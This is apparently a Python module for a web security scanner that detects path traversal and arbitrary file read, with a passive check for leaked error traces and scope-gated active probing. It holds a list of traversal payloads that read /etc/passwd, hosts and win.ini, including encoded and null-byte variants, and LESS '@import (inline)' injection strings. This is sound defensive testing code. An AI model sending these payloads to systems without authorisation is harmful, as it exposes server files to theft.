"""Path Traversal / Arbitrary File Read detector (passive + non-destructive active).

Passive (`detector_fn: passive`):
  - Flags explicit leaked filesystem error stack traces (ENOENT, FileNotFoundException,
    open_basedir) paired with path/file/template/download inputs.
Active (`detector_fn: active`, scope-gated via SafeClient):
  - Targets query/form parameters matching file/path/template/download names and tests
    dot-dot / double-encoded traversal with strict baseline & negative-control filtering.
  - Confirms ONLY on authentic non-baseline OS file signatures (`root:x:0:0:`, `[fonts]`).
"""
from __future__ import annotations

import json
import re
from typing import Any
from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

from checks.base import CheckInput
from checks.common import build_evidence, clean_req_headers, collect_flows, extract_flow_inputs, make_finding
from core.http import SafeClient
from core.models import Confidence, Finding, Severity

_PATH_PARAM_RE = re.compile(
    r"(?i)^(?:file|filepath|filename|path|doc|document|download|template|tpl|page|view|include|report|asset|img)$"
)
_LESS_HINT_PARAM_RE = re.compile(r"(?i)^(?:style|css|less|theme|scss|sass|stylesheet|palette)$")
_LESS_HINT_PATH_RE = re.compile(r"(?i)(/css|/style|/less|/theme|/preview)")
_LESS_ERROR_RE = re.compile(
    r"(?i)(Less_Exception_Parser|less\.ParseError|Unrecognised input|variable\s+@[\w-]+\s+is undefined|"
    r"FileError:\s*['\"][^'\"]+['\"]\s*wasn't found)"
)
_LESS_TRAVERSAL_PROBES: tuple[tuple[str, str], ...] = (
    ("less_import_inline_passwd", '; @import (inline) "/etc/passwd";'),
    ("less_import_inline_dotdot", '} @import (inline) "../../../../../../etc/passwd";'),
    ("less_import_inline_hosts", '; @import (inline) "../../../../../../etc/hosts";'),
)
_DESTRUCTIVE_PATH_RE = re.compile(
    r"(?i)(?:^|[/_-])(delete|remove|destroy|drop|logout|signout|revoke|transfer|pay|checkout|purchase)(?:$|[/_-])"
)
_FS_ERROR_RE = re.compile(
    r"(?i)(ENOENT:\s*no such file|java\.io\.FileNotFoundException|java\.nio\.file\.NoSuchFileException|"
    r"failed to open stream:\s*No such file|open_basedir restriction|PathTooLongException|"
    r"System\.IO\.FileNotFoundException)"
)
_FILE_PROOF_RE = re.compile(
    r"(?:root:[x*]:0:0:|daemon:[x*]:\d+:\d+:|\[fonts\]\s*[\r\n]+\[extensions\]|"
    r"127\.0\.0\.1\s+localhost\b[\s\S]{0,160}::1\s+localhost|# Copyright \(c\) 1993-\d{4} Microsoft Corp)",
    re.I,
)
_TRAVERSAL_PROBES: tuple[tuple[str, str], ...] = (
    ("dotdot_unix_deep", "../../../../../../etc/passwd"),
    ("dotdot_encoded", "..%2f..%2f..%2f..%2fetc%2fpasswd"),
    ("dotdot_double_encoded", "..%252f..%252f..%252f..%252f..%252f..%252fetc%252fpasswd"),
    ("dotdot_nonrecursive_bypass", "....//....//....//....//etc/passwd"),
    ("dotdot_dot_slash_bypass", "..././..././..././..././etc/passwd"),
    ("dotdot_nullbyte", "../../../../../../etc/passwd%00.png"),
    ("direct_absolute_unix", "/etc/passwd"),
    ("file_scheme_unix", "file:///etc/passwd"),
    ("dotdot_etc_hosts", "../../../../../../etc/hosts"),
    ("dotdot_win", "..\\..\\..\\..\\..\\..\\windows\\win.ini"),
    ("direct_win_hosts", "C:/windows/system32/drivers/etc/hosts"),
)


def _trav_finding(
    ci: CheckInput,
    *,
    fid: str,
    title: str,
    severity: str,
    confidence: str,
    endpoint: str,
    param: str = "",
    classification: str,
    methodology: str,
    extra: dict[str, Any] | None = None,
    poc: str = "",
    notes: str = "",
) -> Finding:
    ev = build_evidence(
        classification=classification,
        methodology=methodology,
        target=endpoint,
        param=param,
        remediation="Map user-supplied file identifiers strictly through indirect allowlists/IDs or canonicalize paths with `realpath` and assert `resolved.startswith(base_dir)`.",
        extra=extra,
    )
    return make_finding(
        ci.signature,
        fid=fid,
        title=title,
        category="path-traversal",
        severity=severity,
        confidence=confidence,
        endpoint=endpoint,
        default_ref="OWASP WSTG-ATHZ-01",
        evidence=ev,
        poc=poc,
        notes=notes,
    )


def run_passive(ci: CheckInput) -> list[Finding]:
    out: list[Finding] = []
    seen: set[str] = set()
    for fr in collect_flows(ci):
        body = fr.resp_body or ""
        m = _FS_ERROR_RE.search(body) if body else None
        if not m:
            m_less = _LESS_ERROR_RE.search(body) if body else None
            if m_less:
                ep = (fr.path or "").split("?")[0]
                if ("less", ep) not in seen:
                    seen.add(("less", ep))
                    out.append(_trav_finding(
                        ci,
                        fid="less_code_injection_error",
                        title=f"LESS CSS preprocessor error trace leaked (`{m_less.group(1)}`) at {ep}",
                        severity=Severity.MEDIUM.value,
                        confidence=Confidence.MEDIUM.value,
                        endpoint=ep,
                        classification="LESS Preprocessor Error Disclosure",
                        methodology="passive_less_parser_error_regex",
                        extra={"pattern": m_less.group(1), "status": fr.status},
                        notes="LESS parser trace reveals server-side CSS preprocessing susceptible to `@import (inline)` LFI/SSRF.",
                    ))
            continue
        ep = (fr.path or "").split("?")[0]
        if ep in seen:
            continue
        seen.add(ep)
        out.append(_trav_finding(
            ci,
            fid="path_traversal_fs_error_leak",
            title=f"Filesystem path error trace leaked (`{m.group(1)}`) at {ep}",
            severity=Severity.MEDIUM.value,
            confidence=Confidence.MEDIUM.value,
            endpoint=ep,
            classification="Filesystem Path Error Disclosure",
            methodology="passive_fs_error_regex",
            extra={"pattern": m.group(1), "status": fr.status},
        ))
    return out


def _probe_param_traversal(
    ci: CheckInput,
    ep: str,
    pname: str,
    base_body: str,
    send_fn,
) -> list[Finding]:
    """Run negative-control-gated path traversal probes against one parameter via `send_fn`."""
    if _FILE_PROOF_RE.search(base_body):
        return []
    _ctrl_u, r_ctrl = send_fn("../../../../ar_ctrl_nonexistent_9x", "traversal_neg_ctrl")
    ctrl_body = (r_ctrl.text or "") if r_ctrl is not None else ""
    if _FILE_PROOF_RE.search(ctrl_body):
        return []

    for tech, payload in _TRAVERSAL_PROBES:
        mut_url, r = send_fn(payload, f"traversal:{tech}")
        if r is not None and r.status_code == 200 and _FILE_PROOF_RE.search(r.text or ""):
            return [_trav_finding(
                ci,
                fid="path_traversal_confirmed",
                title=f"Path Traversal / Arbitrary File Read via `{pname}` ({tech}) at {ep}",
                severity=Severity.CRITICAL.value,
                confidence=Confidence.HIGH.value,
                endpoint=ep,
                param=pname,
                classification="Confirmed Arbitrary File Read / Path Traversal",
                methodology=f"active_path_traversal_{tech}",
                extra={"technique": tech, "param": pname, "status": r.status_code, "probe_url": mut_url},
                poc=f"`{mut_url}` returned OS file contents absent in baseline/control.",
            )]
    return []


def _probe_less_import_traversal(
    ci: CheckInput,
    ep: str,
    pname: str,
    base_body: str,
    send_fn,
) -> list[Finding]:
    """Safely check CSS/theme inputs for LESS `@import (inline)` local file inclusion or parser errors."""
    if _FILE_PROOF_RE.search(base_body):
        return []
    _cu, r_ctrl = send_fn('; @import (inline) "../../../../ar_ctrl_nonexistent_9x";', "less_neg_ctrl")
    ctrl_body = (r_ctrl.text or "") if r_ctrl is not None else ""
    if _FILE_PROOF_RE.search(ctrl_body):
        return []

    for tech, payload in _LESS_TRAVERSAL_PROBES:
        mut_url, r = send_fn(payload, f"traversal:{tech}")
        body = (r.text or "") if r is not None else ""
        if r is not None and r.status_code == 200 and _FILE_PROOF_RE.search(body):
            return [_trav_finding(
                ci,
                fid="path_traversal_less_import_lfi",
                title=f"LESS Code Injection `@import (inline)` Arbitrary File Read via `{pname}` at {ep}",
                severity=Severity.CRITICAL.value,
                confidence=Confidence.HIGH.value,
                endpoint=ep,
                param=pname,
                classification="Confirmed LESS Preprocessor LFI via @import (inline)",
                methodology=f"active_less_import_{tech}",
                extra={"technique": tech, "param": pname, "status": r.status_code, "probe_url": mut_url},
                poc=f"`{mut_url}` compiled LESS `@import (inline)` embedding local OS file contents.",
            )]
    return []


def run_active(ci: CheckInput) -> list[Finding]:
    flows = collect_flows(ci)
    if not flows:
        return []
    out: list[Finding] = []
    seen: set[tuple[str, str]] = set()
    client = SafeClient(ci.ctx)

    try:
        for fr in flows:
            method = fr.method.upper()
            p = urlparse(fr.url)
            ep = p.path or "/"
            if _DESTRUCTIVE_PATH_RE.search(ep):
                continue
            hdrs = clean_req_headers(fr.req_headers)

            if method == "GET":
                qs = parse_qsl(p.query, keep_blank_values=True)
                cand_params = [k for k, _ in qs if _PATH_PARAM_RE.match(k)]
                if not cand_params:
                    for surf, k, _v in extract_flow_inputs(fr):
                        if surf == "query" and _PATH_PARAM_RE.match(k):
                            cand_params.append(k)
                less_params = [
                    k for k, _ in qs
                    if (_LESS_HINT_PARAM_RE.match(k) or _LESS_HINT_PATH_RE.search(ep)) and not _PATH_PARAM_RE.match(k)
                ]
                if not cand_params and not less_params:
                    continue
                try:
                    base_r = client.get(fr.url, headers=hdrs, reason="traversal_baseline")
                except Exception:
                    continue
                base_body = (base_r.text or "") if base_r is not None else ""
                def _make_get_sender(pname: str):
                    def _send(val: str, rsn: str, _pn=pname, _qs=qs, _p=p):
                        if any(k == _pn for k, _ in _qs):
                            mut = [(k, val if k == _pn else v) for k, v in _qs]
                        else:
                            mut = list(_qs) + [(_pn, val)]
                        u = urlunparse(_p._replace(query=urlencode(mut)))
                        try:
                            return u, client.get(u, headers=hdrs, reason=rsn)
                        except Exception:
                            return u, None
                    return _send

                for pname in cand_params[:3]:
                    if (ep, pname) in seen:
                        continue
                    seen.add((ep, pname))
                    out.extend(_probe_param_traversal(ci, ep, pname, base_body, _make_get_sender(pname)))

                for pname in less_params[:2]:
                    if ("less", ep, pname) in seen:
                        continue
                    seen.add(("less", ep, pname))
                    out.extend(_probe_less_import_traversal(ci, ep, pname, base_body, _make_get_sender(pname)))

            elif method in ("POST", "PUT", "PATCH") and hasattr(client, "post") and fr.req_body:
                raw = fr.req_body or ""
                base_body = fr.resp_body or ""
                less_ep_hint = bool(_LESS_HINT_PATH_RE.search(ep))
                if raw.lstrip().startswith("{"):
                    try:
                        obj = json.loads(raw)
                    except Exception:
                        obj = None
                    if isinstance(obj, dict):
                        post_json_hdrs = dict(hdrs)
                        post_json_hdrs.setdefault("Content-Type", "application/json")
                        for k, v in list(obj.items())[:5]:
                            if not isinstance(v, str):
                                continue
                            is_trav = bool(_PATH_PARAM_RE.match(k))
                            is_less = not is_trav and bool(_LESS_HINT_PARAM_RE.match(k) or less_ep_hint)
                            if not (is_trav or is_less):
                                continue
                            seen_key = (ep, k) if is_trav else ("less", ep, k)
                            if seen_key in seen:
                                continue
                            seen.add(seen_key)

                            def _send_json(val: str, rsn: str, _k=k, _obj=obj, _m=method, _u=fr.url, _h=post_json_hdrs):
                                mut = dict(_obj)
                                mut[_k] = val
                                try:
                                    r = client.post(_u, headers=_h, content=json.dumps(mut).encode(), reason=rsn) if _m == "POST" else client.request(_m, _u, headers=_h, content=json.dumps(mut).encode(), reason=rsn)
                                    return f"{_m} {ep} ({_k}={val})", r
                                except Exception:
                                    return f"{_m} {ep}", None

                            if is_trav:
                                out.extend(_probe_param_traversal(ci, ep, k, base_body, _send_json))
                            else:
                                out.extend(_probe_less_import_traversal(ci, ep, k, base_body, _send_json))
                            _send_json(v, f"traversal:restore:{k}")
                elif "=" in raw:
                    fp = parse_qsl(raw, keep_blank_values=True)
                    post_form_hdrs = dict(hdrs)
                    post_form_hdrs.setdefault("Content-Type", "application/x-www-form-urlencoded")
                    for idx, (k, orig_v) in enumerate(fp[:5]):
                        is_trav = bool(_PATH_PARAM_RE.match(k))
                        is_less = not is_trav and bool(_LESS_HINT_PARAM_RE.match(k) or less_ep_hint)
                        if not (is_trav or is_less):
                            continue
                        seen_key = (ep, k) if is_trav else ("less", ep, k)
                        if seen_key in seen:
                            continue
                        seen.add(seen_key)

                        def _send_form(val: str, rsn: str, _idx=idx, _k=k, _fp=fp, _m=method, _u=fr.url, _h=post_form_hdrs):
                            mut = [(pk, val if i == _idx else pv) for i, (pk, pv) in enumerate(_fp)]
                            try:
                                r = client.post(_u, headers=_h, content=urlencode(mut).encode(), reason=rsn)
                                return f"{_m} {ep} ({_k}={val})", r
                            except Exception:
                                return f"{_m} {ep}", None

                        if is_trav:
                            out.extend(_probe_param_traversal(ci, ep, k, base_body, _send_form))
                        else:
                            out.extend(_probe_less_import_traversal(ci, ep, k, base_body, _send_form))
                        _send_form(orig_v, f"traversal:restore:{k}")
    finally:
        client.close()
    return out


def run(ci: CheckInput) -> list[Finding]:
    fn = ci.signature.get("detector_fn")
    if fn == "active":
        return run_active(ci)
    if fn == "passive":
        return run_passive(ci)
    return run_passive(ci)

